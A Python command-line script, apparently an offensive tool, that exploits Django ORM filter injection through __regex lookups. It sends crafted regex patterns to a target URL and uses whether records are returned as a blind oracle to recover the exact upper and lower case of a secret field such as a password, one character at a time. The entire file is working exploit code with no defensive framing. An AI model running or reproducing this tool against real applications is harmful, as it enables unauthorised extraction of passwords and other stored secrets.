import asyncio
import re
import argparse
import aiohttp


async def test_pattern(session, semaphore, url, field, pattern, extra_filters, retries=3):
    payload = {**extra_filters, field: pattern}
    for attempt in range(retries):
        try:
            async with semaphore:
                async with session.post(url, json=payload) as response:
                    try:
                        results = await response.json(content_type=None)
                    except Exception:
                        return False
            return isinstance(results, list) and len(results) > 0
        except (aiohttp.ClientError, asyncio.TimeoutError):
            if attempt < retries - 1:
                await asyncio.sleep(0.5 * (attempt + 1))
                continue
            return False
    return False


def build_pattern(known_value, resolved):
    parts = []
    for ch, r in zip(known_value, resolved):
        if r is not None:
            parts.append(re.escape(r))
        elif ch.isalpha():
            parts.append(f"[{ch.lower()}{ch.upper()}]")
        else:
            parts.append(re.escape(ch))
    return "^" + "".join(parts) + "$"


async def recover_case(url, field, known_value, extra_filters, concurrency, delay):
    semaphore = asyncio.Semaphore(concurrency)
    resolved = [None if ch.isalpha() else ch for ch in known_value]

    async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=15)) as session:
        # Sanity check: does the known value match at all, as given?
        sanity_pattern = build_pattern(known_value, resolved)
        sanity_ok = await test_pattern(session, semaphore, url, field, sanity_pattern, extra_filters)
        if not sanity_ok:
            print("SANITY CHECK FAILED — the known value as given does not match at all.")
            print("Check: field name correct? value quoted correctly (use single quotes in PowerShell)? URL correct?")
            return None
        print("Sanity check passed — proceeding with character resolution.\n")

        for i, ch in enumerate(known_value):
            if not ch.isalpha():
                continue

            resolved[i] = ch.lower()
            pattern = build_pattern(known_value, resolved)
            is_match = await test_pattern(session, semaphore, url, field, pattern, extra_filters)

            if is_match:
                print(f"[{i}] '{ch}' -> lowercase confirmed: {ch.lower()}")
            else:
                resolved[i] = ch.upper()
                print(f"[{i}] '{ch}' -> uppercase confirmed: {ch.upper()}")

            if delay:
                await asyncio.sleep(delay)

    result = "".join(resolved)
    print("\nRecovered exact-case value:", result)
    return result


if __name__ == "__main__":
    p = argparse.ArgumentParser(description="Recover exact character case via Django __regex blind injection")
    p.add_argument("-u", "--url", required=True)
    p.add_argument("-f", "--field", required=True, help="e.g. password__regex")
    p.add_argument("-k", "--known", required=True, help="case-insensitively recovered value to fix")
    p.add_argument("-c", "--concurrency", type=int, default=5)
    p.add_argument("-d", "--delay", type=float, default=0.1)
    p.add_argument("--filter", action="append", default=[], help="extra static filter as key=value")
    args = p.parse_args()
    extra = dict(f.split("=", 1) for f in args.filter)
    asyncio.run(recover_case(args.url, args.field, args.known, extra, args.concurrency, args.delay))